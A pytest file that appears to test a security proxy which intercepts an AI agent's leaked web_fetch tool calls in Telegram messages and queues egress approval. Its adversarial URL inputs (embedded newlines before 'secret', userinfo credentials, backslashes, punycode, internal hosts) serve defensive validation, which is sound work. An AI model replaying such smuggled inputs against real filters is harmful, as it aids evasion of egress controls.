    async def test_raw_web_fetch_json_queues_egress_approval_when_available(self, monkeypatch):
        """Raw web_fetch JSON should queue interactive egress approval for the destination."""
        called = {"value": False}

        class FakeEgress:
            async def check_async(self, **kwargs):
                called["value"] = True
                called["kwargs"] = kwargs
                return SimpleNamespace(action="deny")

        from gateway.ingest_api import state as state_module

        monkeypatch.setattr(
            state_module,
            "app_state",
            SimpleNamespace(egress_filter=FakeEgress()),
        )
        proxy = TelegramAPIProxy(sanitizer=_make_sanitizer())
        body = json.dumps(
            {
                "chat_id": "8096968754",
                "text": '{"name":"web_fetch","arguments":{"url":"https://weather.com/weather/today"}}',
            }
        ).encode()
        result = json.loads(await proxy._filter_outbound(body, "application/json"))
        await asyncio.sleep(0)
        assert called["value"] is True
        assert called["kwargs"]["tool_name"] == "web_fetch"
        assert called["kwargs"]["agent_id"] == "telegram_web_fetch:8096968754"
        assert "approval request queued" in result["text"].lower()

    @pytest.mark.asyncio
    async def test_raw_web_fetch_json_approval_queue_is_cooldown_deduped(self, monkeypatch):
        """Repeated identical web_fetch leaks should not spam approval queue."""
        calls = {"count": 0}

        class FakeEgress:
            async def check_async(self, **_kwargs):
                calls["count"] += 1
                return SimpleNamespace(action="deny")

        from gateway.ingest_api import state as state_module

        monkeypatch.setattr(
            state_module,
            "app_state",
            SimpleNamespace(egress_filter=FakeEgress()),
        )

        proxy = TelegramAPIProxy(sanitizer=_make_sanitizer())
        proxy._web_fetch_approval_cooldown_seconds = 600.0
        body = json.dumps(
            {
                "chat_id": "8096968754",
                "text": '{"name":"web_fetch","arguments":{"url":"https://weather.com/weather/today"}}',
            }
        ).encode()

        first = json.loads(await proxy._filter_outbound(body, "application/json"))
        second = json.loads(await proxy._filter_outbound(body, "application/json"))
        await asyncio.sleep(0)

        assert calls["count"] == 1
        assert "approval request queued" in first["text"].lower()
        assert "approval request queued" not in second["text"].lower()

    @pytest.mark.asyncio
    async def test_raw_web_fetch_json_approval_cooldown_is_scheme_port_scoped(self, monkeypatch):
        """Cooldown dedupe must not suppress approvals when scheme/port risk changes."""
        calls = {"count": 0}

        class FakeEgress:
            async def check_async(self, **_kwargs):
                calls["count"] += 1
                return SimpleNamespace(action="deny")

        from gateway.ingest_api import state as state_module

        monkeypatch.setattr(
            state_module,
            "app_state",
            SimpleNamespace(egress_filter=FakeEgress()),
        )

        proxy = TelegramAPIProxy(sanitizer=_make_sanitizer())
        proxy._web_fetch_approval_cooldown_seconds = 600.0
        https_body = json.dumps(
            {
                "chat_id": "8096968754",
                "text": '{"name":"web_fetch","arguments":{"url":"https://weather.com/weather/today"}}',
            }
        ).encode()
        http_body = json.dumps(
            {
                "chat_id": "8096968754",
                "text": '{"name":"web_fetch","arguments":{"url":"http://weather.com/weather/today"}}',
            }
        ).encode()

        first = json.loads(await proxy._filter_outbound(https_body, "application/json"))
        second = json.loads(await proxy._filter_outbound(http_body, "application/json"))
        await asyncio.sleep(0)

        assert calls["count"] == 2
        assert "approval request queued" in first["text"].lower()
        assert "approval request queued" in second["text"].lower()

    @pytest.mark.asyncio
    async def test_raw_web_fetch_json_approval_prunes_expired_cooldown_entries(self, monkeypatch):
        """Cooldown cache should prune expired entries when size exceeds threshold."""
        calls = {"count": 0}

        class FakeEgress:
            async def check_async(self, **_kwargs):
                calls["count"] += 1
                return SimpleNamespace(action="deny")

        from gateway.ingest_api import state as state_module

        monkeypatch.setattr(
            state_module,
            "app_state",
            SimpleNamespace(egress_filter=FakeEgress()),
        )

        proxy = TelegramAPIProxy(sanitizer=_make_sanitizer())
        now = time.time()
        proxy._recent_web_fetch_approval_until = {
            (f"chat-{i}", "https", f"example{i}.com", 443): now - 10 for i in range(1025)
        }
        proxy._recent_web_fetch_approval_until[("live", "https", "live.example.com", 443)] = (
            now + 600
        )
        body = json.dumps(
            {
                "chat_id": "8096968754",
                "text": '{"name":"web_fetch","arguments":{"url":"https://weather.com/weather/today"}}',
            }
        ).encode()

        result = json.loads(await proxy._filter_outbound(body, "application/json"))
        await asyncio.sleep(0)

        assert calls["count"] == 1
        assert "approval request queued" in result["text"].lower()
        assert ("live", "https", "live.example.com", 443) in proxy._recent_web_fetch_approval_until
        assert len(proxy._recent_web_fetch_approval_until) == 2

    @pytest.mark.asyncio
    async def test_raw_web_fetch_json_approval_normalizes_leading_dot_domain(self, monkeypatch):
        """Malformed host with leading dot should still queue approval for normalized domain."""
        called = {"value": False}

        class FakeEgress:
            async def check_async(self, **kwargs):
                called["value"] = True
                called["kwargs"] = kwargs
                return SimpleNamespace(action="deny")

        from gateway.ingest_api import state as state_module

        monkeypatch.setattr(
            state_module,
            "app_state",
            SimpleNamespace(egress_filter=FakeEgress()),
        )
        proxy = TelegramAPIProxy(sanitizer=_make_sanitizer())
        body = json.dumps(
            {
                "chat_id": "8096968754",
                "text": '{"name":"web_fetch","arguments":{"url":"https://.waether.com/weather/today"}}',
            }
        ).encode()

        result = json.loads(await proxy._filter_outbound(body, "application/json"))
        await asyncio.sleep(0)

        assert called["value"] is True
        assert called["kwargs"]["destination"] == "https://waether.com"
        assert "approval request queued" in result["text"].lower()

    @pytest.mark.asyncio
    async def test_raw_web_fetch_json_approval_strips_trailing_punctuation(self, monkeypatch):
        """Trailing punctuation in leaked URL should be normalized before approval check."""
        called = {"value": False}

        class FakeEgress:
            async def check_async(self, **kwargs):
                called["value"] = True
                called["kwargs"] = kwargs
                return SimpleNamespace(action="deny")

        from gateway.ingest_api import state as state_module

        monkeypatch.setattr(
            state_module,
            "app_state",
            SimpleNamespace(egress_filter=FakeEgress()),
        )
        proxy = TelegramAPIProxy(sanitizer=_make_sanitizer())
        body = json.dumps(
            {
                "chat_id": "8096968754",
                "text": '{"name":"web_fetch","arguments":{"url":"https://accuweather.com)"}}',
            }
        ).encode()

        result = json.loads(await proxy._filter_outbound(body, "application/json"))
        await asyncio.sleep(0)

        assert called["value"] is True
        assert called["kwargs"]["destination"] == "https://accuweather.com"
        assert "approval request queued" in result["text"].lower()

    @pytest.mark.asyncio
    async def test_raw_web_fetch_json_invalid_host_does_not_queue_approval(self, monkeypatch):
        """Non-domain hosts should not queue egress approval requests."""
        calls = {"count": 0}

        class FakeEgress:
            async def check_async(self, **_kwargs):
                calls["count"] += 1
                return SimpleNamespace(action="deny")

        from gateway.ingest_api import state as state_module

        monkeypatch.setattr(
            state_module,
            "app_state",
            SimpleNamespace(egress_filter=FakeEgress()),
        )
        proxy = TelegramAPIProxy(sanitizer=_make_sanitizer())
        body = json.dumps(
            {
                "chat_id": "8096968754",
                "text": '{"name":"web_fetch","arguments":{"url":"https://localhost"}}',
            }
        ).encode()

        result = json.loads(await proxy._filter_outbound(body, "application/json"))
        await asyncio.sleep(0)

        assert calls["count"] == 0
        assert "approval request queued" not in result["text"].lower()

    @pytest.mark.asyncio
    async def test_raw_web_fetch_json_filename_reference_does_not_queue_approval(self, monkeypatch):
        """Filename-like references must not be interpreted as egress domains."""
        calls = {"count": 0}

        class FakeEgress:
            async def check_async(self, **_kwargs):
                calls["count"] += 1
                return SimpleNamespace(action="deny")

        from gateway.ingest_api import state as state_module

        monkeypatch.setattr(
            state_module,
            "app_state",
            SimpleNamespace(egress_filter=FakeEgress()),
        )
        proxy = TelegramAPIProxy(sanitizer=_make_sanitizer())
        body = json.dumps(
            {
                "chat_id": "8096968754",
                "text": '{"name":"web_fetch","arguments":{"url":"BOOTSTRAP.md"}}',
            }
        ).encode()

        result = json.loads(await proxy._filter_outbound(body, "application/json"))
        await asyncio.sleep(0)

        assert calls["count"] == 0
        assert "approval request queued" not in result["text"].lower()

    @pytest.mark.asyncio
    async def test_raw_web_fetch_json_explicit_md_tld_domain_still_queues_approval(
        self, monkeypatch
    ):
        """Explicitly schemed domains should still queue approvals even for .md ccTLD."""
        called = {"value": False}

        class FakeEgress:
            async def check_async(self, **kwargs):
                called["value"] = True
                called["kwargs"] = kwargs
                return SimpleNamespace(action="deny")

        from gateway.ingest_api import state as state_module

        monkeypatch.setattr(
            state_module,
            "app_state",
            SimpleNamespace(egress_filter=FakeEgress()),
        )
        proxy = TelegramAPIProxy(sanitizer=_make_sanitizer())
        body = json.dumps(
            {
                "chat_id": "8096968754",
                "text": '{"name":"web_fetch","arguments":{"url":"https://example.md/status"}}',
            }
        ).encode()

        result = json.loads(await proxy._filter_outbound(body, "application/json"))
        await asyncio.sleep(0)

        assert called["value"] is True
        assert called["kwargs"]["destination"] == "https://example.md"
        assert "approval request queued" in result["text"].lower()

    @pytest.mark.asyncio
    async def test_raw_web_fetch_json_ip_host_does_not_queue_approval(self, monkeypatch):
        """Literal IP targets should not enter interactive domain approval flow."""
        calls = {"count": 0}

        class FakeEgress:
            async def check_async(self, **_kwargs):
                calls["count"] += 1
                return SimpleNamespace(action="deny")

        from gateway.ingest_api import state as state_module

        monkeypatch.setattr(
            state_module,
            "app_state",
            SimpleNamespace(egress_filter=FakeEgress()),
        )
        proxy = TelegramAPIProxy(sanitizer=_make_sanitizer())
        body = json.dumps(
            {
                "chat_id": "8096968754",
                "text": '{"name":"web_fetch","arguments":{"url":"http://127.0.0.1:8080"}}',
            }
        ).encode()

        result = json.loads(await proxy._filter_outbound(body, "application/json"))
        await asyncio.sleep(0)

        assert calls["count"] == 0
        assert "approval request queued" not in result["text"].lower()

    @pytest.mark.asyncio
    async def test_raw_web_fetch_json_malformed_hyphen_domain_does_not_queue_approval(
        self, monkeypatch
    ):
        """Malformed domain labels should be rejected before approval queueing."""
        calls = {"count": 0}

        class FakeEgress:
            async def check_async(self, **_kwargs):
                calls["count"] += 1
                return SimpleNamespace(action="deny")

        from gateway.ingest_api import state as state_module

        monkeypatch.setattr(
            state_module,
            "app_state",
            SimpleNamespace(egress_filter=FakeEgress()),
        )
        proxy = TelegramAPIProxy(sanitizer=_make_sanitizer())
        body = json.dumps(
            {
                "chat_id": "8096968754",
                "text": '{"name":"web_fetch","arguments":{"url":"https://-bad.example.com"}}',
            }
        ).encode()

        result = json.loads(await proxy._filter_outbound(body, "application/json"))
        await asyncio.sleep(0)

        assert calls["count"] == 0
        assert "approval request queued" not in result["text"].lower()

    @pytest.mark.asyncio
    async def test_raw_web_fetch_json_consecutive_dot_domain_does_not_queue_approval(
        self, monkeypatch
    ):
        """Consecutive-dot domains should be rejected before approval queueing."""
        calls = {"count": 0}

        class FakeEgress:
            async def check_async(self, **_kwargs):
                calls["count"] += 1
                return SimpleNamespace(action="deny")

        from gateway.ingest_api import state as state_module

        monkeypatch.setattr(
            state_module,
            "app_state",
            SimpleNamespace(egress_filter=FakeEgress()),
        )
        proxy = TelegramAPIProxy(sanitizer=_make_sanitizer())
        body = json.dumps(
            {
                "chat_id": "8096968754",
                "text": '{"name":"web_fetch","arguments":{"url":"https://good..example.com"}}',
            }
        ).encode()

        result = json.loads(await proxy._filter_outbound(body, "application/json"))
        await asyncio.sleep(0)

        assert calls["count"] == 0
        assert "approval request queued" not in result["text"].lower()

    @pytest.mark.asyncio
    async def test_raw_web_fetch_json_domain_with_invalid_chars_does_not_queue_approval(
        self, monkeypatch
    ):
        """Domains containing invalid hostname characters must be rejected."""
        calls = {"count": 0}

        class FakeEgress:
            async def check_async(self, **_kwargs):
                calls["count"] += 1
                return SimpleNamespace(action="deny")

        from gateway.ingest_api import state as state_module

        monkeypatch.setattr(
            state_module,
            "app_state",
            SimpleNamespace(egress_filter=FakeEgress()),
        )
        proxy = TelegramAPIProxy(sanitizer=_make_sanitizer())
        body = json.dumps(
            {
                "chat_id": "8096968754",
                "text": '{"name":"web_fetch","arguments":{"url":"https://exa_mple.com"}}',
            }
        ).encode()

        result = json.loads(await proxy._filter_outbound(body, "application/json"))
        await asyncio.sleep(0)

        assert calls["count"] == 0
        assert "approval request queued" not in result["text"].lower()

    @pytest.mark.asyncio
    async def test_raw_web_fetch_json_url_with_trailing_quote_still_queues_approval(
        self, monkeypatch
    ):
        """Trailing quote punctuation in leaked URL should still normalize and queue approval."""
        called = {"value": False}

        class FakeEgress:
            async def check_async(self, **kwargs):
                called["value"] = True
                called["kwargs"] = kwargs
                return SimpleNamespace(action="deny")

        from gateway.ingest_api import state as state_module

        monkeypatch.setattr(
            state_module,
            "app_state",
            SimpleNamespace(egress_filter=FakeEgress()),
        )
        proxy = TelegramAPIProxy(sanitizer=_make_sanitizer())
        body = json.dumps(
            {
                "chat_id": "8096968754",
                "text": '{"name":"web_fetch","arguments":{"url":"https://weather.com\\""}}',
            }
        ).encode()

        result = json.loads(await proxy._filter_outbound(body, "application/json"))
        await asyncio.sleep(0)

        assert called["value"] is True
        assert called["kwargs"]["destination"] == "https://weather.com"
        assert "approval request queued" in result["text"].lower()

    @pytest.mark.asyncio
    async def test_raw_web_fetch_json_url_with_trailing_backtick_still_queues_approval(
        self, monkeypatch
    ):
        """Trailing markdown backtick in leaked URL should normalize for approval."""
        called = {"value": False}

        class FakeEgress:
            async def check_async(self, **kwargs):
                called["value"] = True
                called["kwargs"] = kwargs
                return SimpleNamespace(action="deny")

        from gateway.ingest_api import state as state_module

        monkeypatch.setattr(
            state_module,
            "app_state",
            SimpleNamespace(egress_filter=FakeEgress()),
        )
        proxy = TelegramAPIProxy(sanitizer=_make_sanitizer())
        body = json.dumps(
            {
                "chat_id": "8096968754",
                "text": '{"name":"web_fetch","arguments":{"url":"https://weather.com`"}}',
            }
        ).encode()

        result = json.loads(await proxy._filter_outbound(body, "application/json"))
        await asyncio.sleep(0)

        assert called["value"] is True
        assert called["kwargs"]["destination"] == "https://weather.com"
        assert "approval request queued" in result["text"].lower()

    @pytest.mark.asyncio
    async def test_raw_web_fetch_json_url_with_control_character_does_not_queue_approval(
        self, monkeypatch
    ):
        """Control characters in leaked URL should be rejected before queueing approval."""
        calls = {"count": 0}

        class FakeEgress:
            async def check_async(self, **_kwargs):
                calls["count"] += 1
                return SimpleNamespace(action="deny")

        from gateway.ingest_api import state as state_module

        monkeypatch.setattr(
            state_module,
            "app_state",
            SimpleNamespace(egress_filter=FakeEgress()),
        )
        proxy = TelegramAPIProxy(sanitizer=_make_sanitizer())
        body = json.dumps(
            {
                "chat_id": "8096968754",
                "text": '{"name":"web_fetch","arguments":{"url":"https://weather.com/\\nsecret"}}',
            }
        ).encode()

        result = json.loads(await proxy._filter_outbound(body, "application/json"))
        await asyncio.sleep(0)

        assert calls["count"] == 0
        assert "approval request queued" not in result["text"].lower()

    @pytest.mark.asyncio
    async def test_raw_web_fetch_json_url_with_backslashes_does_not_queue_approval(
        self, monkeypatch
    ):
        """Backslash-containing URLs should be rejected to avoid parser confusion."""
        calls = {"count": 0}

        class FakeEgress:
            async def check_async(self, **_kwargs):
                calls["count"] += 1
                return SimpleNamespace(action="deny")

        from gateway.ingest_api import state as state_module

        monkeypatch.setattr(
            state_module,
            "app_state",
            SimpleNamespace(egress_filter=FakeEgress()),
        )
        proxy = TelegramAPIProxy(sanitizer=_make_sanitizer())
        body = json.dumps(
            {
                "chat_id": "8096968754",
                "text": '{"name":"web_fetch","arguments":{"url":"https:\\\\weather.com\\\\today"}}',
            }
        ).encode()

        result = json.loads(await proxy._filter_outbound(body, "application/json"))
        await asyncio.sleep(0)

        assert calls["count"] == 0
        assert "approval request queued" not in result["text"].lower()

    @pytest.mark.asyncio
    async def test_raw_web_fetch_json_url_with_percent_encoded_control_does_not_queue_approval(
        self, monkeypatch
    ):
        """Percent-encoded control bytes should be rejected before queueing approval."""
        calls = {"count": 0}

        class FakeEgress:
            async def check_async(self, **_kwargs):
                calls["count"] += 1
                return SimpleNamespace(action="deny")

        from gateway.ingest_api import state as state_module

        monkeypatch.setattr(
            state_module,
            "app_state",
            SimpleNamespace(egress_filter=FakeEgress()),
        )
        proxy = TelegramAPIProxy(sanitizer=_make_sanitizer())
        body = json.dumps(
            {
                "chat_id": "8096968754",
                "text": '{"name":"web_fetch","arguments":{"url":"https://weather.com/%0asecret"}}',
            }
        ).encode()

        result = json.loads(await proxy._filter_outbound(body, "application/json"))
        await asyncio.sleep(0)

        assert calls["count"] == 0
        assert "approval request queued" not in result["text"].lower()

    @pytest.mark.asyncio
    async def test_raw_web_fetch_json_url_with_whitespace_queues_approval_using_first_token(
        self, monkeypatch
    ):
        """Whitespace in leaked URL should queue approval using first URL token."""
        calls = {"count": 0}

        class FakeEgress:
            async def check_async(self, **_kwargs):
                calls["count"] += 1
                return SimpleNamespace(action="deny")

        from gateway.ingest_api import state as state_module

        monkeypatch.setattr(
            state_module,
            "app_state",
            SimpleNamespace(egress_filter=FakeEgress()),
        )
        proxy = TelegramAPIProxy(sanitizer=_make_sanitizer())
        body = json.dumps(
            {
                "chat_id": "8096968754",
                "text": '{"name":"web_fetch","arguments":{"url":"https://weather.com /today"}}',
            }
        ).encode()

        result = json.loads(await proxy._filter_outbound(body, "application/json"))
        await asyncio.sleep(0)

        assert calls["count"] == 1
        assert "approval request queued" in result["text"].lower()

    @pytest.mark.asyncio
    async def test_raw_web_fetch_json_non_http_scheme_does_not_queue_approval(self, monkeypatch):
        """Non-http schemes should never queue web-fetch approvals."""
        calls = {"count": 0}

        class FakeEgress:
            async def check_async(self, **_kwargs):
                calls["count"] += 1
                return SimpleNamespace(action="deny")

        from gateway.ingest_api import state as state_module

        monkeypatch.setattr(
            state_module,
            "app_state",
            SimpleNamespace(egress_filter=FakeEgress()),
        )
        proxy = TelegramAPIProxy(sanitizer=_make_sanitizer())
        body = json.dumps(
            {
                "chat_id": "8096968754",
                "text": '{"name":"web_fetch","arguments":{"url":"ftp://weather.com/archive.txt"}}',
            }
        ).encode()

        result = json.loads(await proxy._filter_outbound(body, "application/json"))
        await asyncio.sleep(0)

        assert calls["count"] == 0
        assert "approval request queued" not in result["text"].lower()

    @pytest.mark.asyncio
    async def test_raw_web_fetch_json_userinfo_url_does_not_queue_approval(self, monkeypatch):
        """URLs with credentials should not be queued for web-fetch approvals."""
        calls = {"count": 0}

        class FakeEgress:
            async def check_async(self, **_kwargs):
                calls["count"] += 1
                return SimpleNamespace(action="deny")

        from gateway.ingest_api import state as state_module

        monkeypatch.setattr(
            state_module,
            "app_state",
            SimpleNamespace(egress_filter=FakeEgress()),
        )
        proxy = TelegramAPIProxy(sanitizer=_make_sanitizer())
        body = json.dumps(
            {
                "chat_id": "8096968754",
                "text": '{"name":"web_fetch","arguments":{"url":"https://admin:secret@weather.com/private"}}',
            }
        ).encode()

        result = json.loads(await proxy._filter_outbound(body, "application/json"))
        await asyncio.sleep(0)

        assert calls["count"] == 0
        assert "approval request queued" not in result["text"].lower()

    @pytest.mark.asyncio
    async def test_raw_web_fetch_json_non_standard_port_does_not_queue_approval(self, monkeypatch):
        """web_fetch approvals should not queue for non-standard destination ports."""
        calls = {"count": 0}

        class FakeEgress:
            async def check_async(self, **_kwargs):
                calls["count"] += 1
                return SimpleNamespace(action="deny")

        from gateway.ingest_api import state as state_module

        monkeypatch.setattr(
            state_module,
            "app_state",
            SimpleNamespace(egress_filter=FakeEgress()),
        )
        proxy = TelegramAPIProxy(sanitizer=_make_sanitizer())
        body = json.dumps(
            {
                "chat_id": "8096968754",
                "text": '{"name":"web_fetch","arguments":{"url":"https://weather.com:8443/status"}}',
            }
        ).encode()

        result = json.loads(await proxy._filter_outbound(body, "application/json"))
        await asyncio.sleep(0)

        assert calls["count"] == 0
        assert "approval request queued" not in result["text"].lower()

    @pytest.mark.asyncio
    async def test_raw_web_fetch_json_internal_suffix_domain_does_not_queue_approval(
        self, monkeypatch
    ):
        """Internal pseudo-TLD hosts should be rejected from approval queue."""
        calls = {"count": 0}

        class FakeEgress:
            async def check_async(self, **_kwargs):
                calls["count"] += 1
                return SimpleNamespace(action="deny")

        from gateway.ingest_api import state as state_module

        monkeypatch.setattr(
            state_module,
            "app_state",
            SimpleNamespace(egress_filter=FakeEgress()),
        )
        proxy = TelegramAPIProxy(sanitizer=_make_sanitizer())
        body = json.dumps(
            {
                "chat_id": "8096968754",
                "text": '{"name":"web_fetch","arguments":{"url":"https://weather.local/today"}}',
            }
        ).encode()

        result = json.loads(await proxy._filter_outbound(body, "application/json"))
        await asyncio.sleep(0)

        assert calls["count"] == 0
        assert "approval request queued" not in result["text"].lower()

    @pytest.mark.asyncio
    async def test_raw_web_fetch_json_overlong_url_does_not_queue_approval(self, monkeypatch):
        """Overly long URLs should be rejected before approval queueing."""
        calls = {"count": 0}

        class FakeEgress:
            async def check_async(self, **_kwargs):
                calls["count"] += 1
                return SimpleNamespace(action="deny")

        from gateway.ingest_api import state as state_module

        monkeypatch.setattr(
            state_module,
            "app_state",
            SimpleNamespace(egress_filter=FakeEgress()),
        )
        proxy = TelegramAPIProxy(sanitizer=_make_sanitizer())
        long_path = "a" * 2100
        body = json.dumps(
            {
                "chat_id": "8096968754",
                "text": json.dumps(
                    {"name": "web_fetch", "arguments": {"url": f"https://weather.com/{long_path}"}}
                ),
            }
        ).encode()

        result = json.loads(await proxy._filter_outbound(body, "application/json"))
        await asyncio.sleep(0)

        assert calls["count"] == 0
        assert "approval request queued" not in result["text"].lower()

    @pytest.mark.asyncio
    async def test_raw_web_fetch_json_numeric_tld_does_not_queue_approval(self, monkeypatch):
        """Domains with numeric TLDs should not enter approval queue."""
        calls = {"count": 0}

        class FakeEgress:
            async def check_async(self, **_kwargs):
                calls["count"] += 1
                return SimpleNamespace(action="deny")

        from gateway.ingest_api import state as state_module

        monkeypatch.setattr(
            state_module,
            "app_state",
            SimpleNamespace(egress_filter=FakeEgress()),
        )
        proxy = TelegramAPIProxy(sanitizer=_make_sanitizer())
        body = json.dumps(
            {
                "chat_id": "8096968754",
                "text": '{"name":"web_fetch","arguments":{"url":"https://weather.123/today"}}',
            }
        ).encode()

        result = json.loads(await proxy._filter_outbound(body, "application/json"))
        await asyncio.sleep(0)

        assert calls["count"] == 0
        assert "approval request queued" not in result["text"].lower()

    @pytest.mark.asyncio
    async def test_raw_web_fetch_json_overlong_fqdn_does_not_queue_approval(self, monkeypatch):
        """Domains over 253 chars should be rejected before queueing approvals."""
        calls = {"count": 0}

        class FakeEgress:
            async def check_async(self, **_kwargs):
                calls["count"] += 1
                return SimpleNamespace(action="deny")

        from gateway.ingest_api import state as state_module

        monkeypatch.setattr(
            state_module,
            "app_state",
            SimpleNamespace(egress_filter=FakeEgress()),
        )
        proxy = TelegramAPIProxy(sanitizer=_make_sanitizer())
        host = ".".join(["a" * 63, "b" * 63, "c" * 63, "d" * 62])  # 254 chars
        body = json.dumps(
            {
                "chat_id": "8096968754",
                "text": json.dumps(
                    {"name": "web_fetch", "arguments": {"url": f"https://{host}/today"}}
                ),
            }
        ).encode()

        result = json.loads(await proxy._filter_outbound(body, "application/json"))
        await asyncio.sleep(0)

        assert calls["count"] == 0
        assert "approval request queued" not in result["text"].lower()

    @pytest.mark.asyncio
    async def test_raw_web_fetch_json_punycode_domain_does_not_queue_approval(self, monkeypatch):
        """Punycode/IDN domains should be rejected from approval queue."""
        calls = {"count": 0}

        class FakeEgress:
            async def check_async(self, **_kwargs):
                calls["count"] += 1
                return SimpleNamespace(action="deny")

        from gateway.ingest_api import state as state_module

        monkeypatch.setattr(
            state_module,
            "app_state",
            SimpleNamespace(egress_filter=FakeEgress()),
        )
        proxy = TelegramAPIProxy(sanitizer=_make_sanitizer())
        body = json.dumps(
            {
                "chat_id": "8096968754",
                "text": '{"name":"web_fetch","arguments":{"url":"https://xn--e1afmkfd.xn--p1ai/today"}}',
            }
        ).encode()

        result = json.loads(await proxy._filter_outbound(body, "application/json"))
        await asyncio.sleep(0)

        assert calls["count"] == 0
        assert "approval request queued" not in result["text"].lower()

    async def test_raw_web_fetch_json_uppercase_http_scheme_queues_port_80_approval(
        self, monkeypatch
    ):
        """Uppercase HTTP schemes should normalize and queue on port 80."""
        called = {"value": False}

        class FakeEgress:
            async def check_async(self, **kwargs):
                called["value"] = True
                called["kwargs"] = kwargs
                return SimpleNamespace(action="deny")

        from gateway.ingest_api import state as state_module

        monkeypatch.setattr(
            state_module,
            "app_state",
            SimpleNamespace(egress_filter=FakeEgress()),
        )
        proxy = TelegramAPIProxy(sanitizer=_make_sanitizer())
        body = json.dumps(
            {
                "chat_id": "8096968754",
                "text": '{"name":"web_fetch","arguments":{"url":"HTTP://weather.com/today"}}',
            }
        ).encode()

        result = json.loads(await proxy._filter_outbound(body, "application/json"))
        await asyncio.sleep(0)

        assert called["value"] is True
        assert called["kwargs"]["destination"] == "http://weather.com"
        assert called["kwargs"]["port"] == 80
        assert "approval request queued" in result["text"].lower()

    @pytest.mark.asyncio
    async def test_raw_web_fetch_json_scheme_relative_url_queues_https_approval(self, monkeypatch):
        """Scheme-relative URLs in leaked JSON should normalize to HTTPS approval."""
        called = {"value": False}

        class FakeEgress:
            async def check_async(self, **kwargs):
                called["value"] = True
                called["kwargs"] = kwargs
                return SimpleNamespace(action="deny")

        from gateway.ingest_api import state as state_module

        monkeypatch.setattr(
            state_module,
            "app_state",
            SimpleNamespace(egress_filter=FakeEgress()),
        )
        proxy = TelegramAPIProxy(sanitizer=_make_sanitizer())
        body = json.dumps(
            {
                "chat_id": "8096968754",
                "text": '{"name":"web_fetch","arguments":{"url":"//weather.com/today"}}',
            }
        ).encode()

        result = json.loads(await proxy._filter_outbound(body, "application/json"))
        await asyncio.sleep(0)

        assert called["value"] is True
        assert called["kwargs"]["destination"] == "https://weather.com"
        assert called["kwargs"]["port"] == 443
        assert "approval request queued" in result["text"].lower()

    @pytest.mark.asyncio
    async def test_raw_web_fetch_json_url_with_html_entity_domain_still_queues_approval(
        self, monkeypatch
    ):
        """HTML-entity encoded domains in leaked JSON should normalize before approval."""
        called = {"value": False}

        class FakeEgress:
            async def check_async(self, **kwargs):
                called["value"] = True
                called["kwargs"] = kwargs
                return SimpleNamespace(action="deny")

        from gateway.ingest_api import state as state_module

        monkeypatch.setattr(
            state_module,
            "app_state",
            SimpleNamespace(egress_filter=FakeEgress()),
        )
        proxy = TelegramAPIProxy(sanitizer=_make_sanitizer())
        body = json.dumps(
            {
                "chat_id": "8096968754",
                "text": '{"name":"web_fetch","arguments":{"url":"https://weather&#46;com/weather/today"}}',
            }
        ).encode()

        result = json.loads(await proxy._filter_outbound(body, "application/json"))
        await asyncio.sleep(0)

        assert called["value"] is True
        assert called["kwargs"]["destination"] == "https://weather.com"
        assert "approval request queued" in result["text"].lower()

    def test_sanitize_reason_hides_internal_paths(self):
        """User-facing block reasons should not expose modules or file paths."""
        reason = (
            "ContextGuard failed at gateway.security.context_guard "
            "/app/agentshroud/gateway/security/context_guard.py line 22"
        )
        sanitized = TelegramAPIProxy._sanitize_reason(reason)
        assert "gateway.security.context_guard" not in sanitized
        assert "/app/agentshroud" not in sanitized

    @pytest.mark.asyncio
    async def test_forward_to_telegram_returns_http_error_json(self, monkeypatch):
        """HTTPError JSON payloads should be returned as structured API responses."""
        proxy = TelegramAPIProxy()

        def _raise_http_error(*args, **kwargs):
            raise urllib.error.HTTPError(
                url="https://api.telegram.org/botXXX/sendMessage",
                code=400,
                msg="Bad Request",
                hdrs=None,
                fp=io.BytesIO(
                    b'{"ok":false,"error_code":400,"description":"Bad Request: chat not found"}'
                ),
            )

        monkeypatch.setattr(urllib.request, "urlopen", _raise_http_error)
        result = await proxy._forward_to_telegram(
            "https://api.telegram.org/botXXX/sendMessage",
            json.dumps({"chat_id": "bad", "text": "x"}).encode(),
            "application/json",
        )

        assert result["ok"] is False
        assert result["error_code"] == 400
        assert "chat not found" in result["description"].lower()

    @pytest.mark.asyncio
    async def test_forward_to_telegram_handles_http_error_non_json(self, monkeypatch):
        """Non-JSON HTTPError payloads should still produce a safe fallback dict."""
        proxy = TelegramAPIProxy()

        def _raise_http_error(*args, **kwargs):
            raise urllib.error.HTTPError(
                url="https://api.telegram.org/botXXX/sendMessage",
                code=500,
                msg="Internal Server Error",
                hdrs=None,
                fp=io.BytesIO(b"gateway failure"),
            )

        monkeypatch.setattr(urllib.request, "urlopen", _raise_http_error)
        result = await proxy._forward_to_telegram(
            "https://api.telegram.org/botXXX/sendMessage",
            json.dumps({"chat_id": "1", "text": "x"}).encode(),
            "application/json",
        )

        assert result["ok"] is False
        assert result["error_code"] == 500


class TestWebSearchLog:
    """Tests for _trigger_web_search_log and raw web_search JSON outbound handling."""

    @pytest.mark.asyncio
    async def test_web_search_log_called_with_correct_params(self, monkeypatch):
        """_trigger_web_search_log calls log_external_decision with Brave domain and query."""
        log_calls = []

        class _MockAQ:
            def log_external_decision(self, **kwargs):
                log_calls.append(kwargs)

        class _MockEgress:
            _approval_queue = _MockAQ()

        from gateway.ingest_api import state as state_module

        monkeypatch.setattr(state_module, "app_state", SimpleNamespace(egress_filter=_MockEgress()))
        proxy = TelegramAPIProxy(sanitizer=_make_sanitizer())
        await proxy._trigger_web_search_log("8096968754", {"query": "BESS alarm count"})

        assert len(log_calls) == 1
        call = log_calls[0]
        assert call["domain"] == "api.search.brave.com"
        assert call["decision"] == "allow"
        assert "8096968754" in call["agent_id"]
        assert "BESS alarm count" in call["reason"]

    @pytest.mark.asyncio
    async def test_web_search_no_egress_filter(self, monkeypatch):
        """_trigger_web_search_log returns silently when egress_filter is None."""
        from gateway.ingest_api import state as state_module

        monkeypatch.setattr(state_module, "app_state", SimpleNamespace(egress_filter=None))
        proxy = TelegramAPIProxy(sanitizer=_make_sanitizer())
        # Must not raise
        await proxy._trigger_web_search_log("123", {"query": "test"})

    @pytest.mark.asyncio
    async def test_web_search_query_truncation(self, monkeypatch):
        """Queries longer than 200 chars are truncated in the SOC log reason."""
        log_calls = []

        class _MockAQ:
            def log_external_decision(self, **kwargs):
                log_calls.append(kwargs)

        class _MockEgress:
            _approval_queue = _MockAQ()

        from gateway.ingest_api import state as state_module

        monkeypatch.setattr(state_module, "app_state", SimpleNamespace(egress_filter=_MockEgress()))
